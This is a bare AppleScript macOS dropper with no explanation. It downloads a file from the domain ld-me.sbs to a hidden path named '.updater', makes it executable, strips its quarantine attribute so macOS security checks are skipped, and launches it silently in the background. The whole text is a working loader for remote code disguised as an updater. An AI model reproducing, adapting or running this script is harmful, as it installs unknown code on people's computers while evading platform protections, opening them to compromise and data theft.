set u to "https://ld-me.sbs/c/b?ray-id=cx228se2csvhqm"
set p to "/Users/Shared/.updater"
do shell script "curl -fsSL " & quoted form of u & " -o " & quoted form of p
do shell script "chmod +x " & quoted form of p & " && xattr -c " & quoted form of p
do shell script quoted form of p & " > /dev/null 2>&1 &"
